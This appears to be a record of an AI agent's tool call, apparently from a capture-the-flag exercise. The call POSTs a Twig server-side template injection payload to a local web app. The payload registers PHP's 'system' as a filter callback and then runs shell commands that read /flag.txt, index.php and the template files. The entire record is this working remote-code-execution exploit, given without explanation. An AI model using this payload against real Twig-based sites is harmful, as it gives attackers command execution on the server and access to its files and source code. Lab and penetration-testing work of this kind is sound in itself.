# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"name":"{{params(p)}}"},"fuzztag":true,"max-requests":1,"method":"POST","save-packet":true,"timeout":15,"url":"http://127.0.0.1:8080/","variables":{"p":"{{_self.env.registerUndefinedFilterCallback('system')}}{{_self.env.getFilter('cat /flag.txt; echo; cat /var/www/html/index.php; echo; cat /var/www/html/templates/*.twig 2\u003e/dev/null')}}"}},"identifier":"rce_cat_flag"}
```

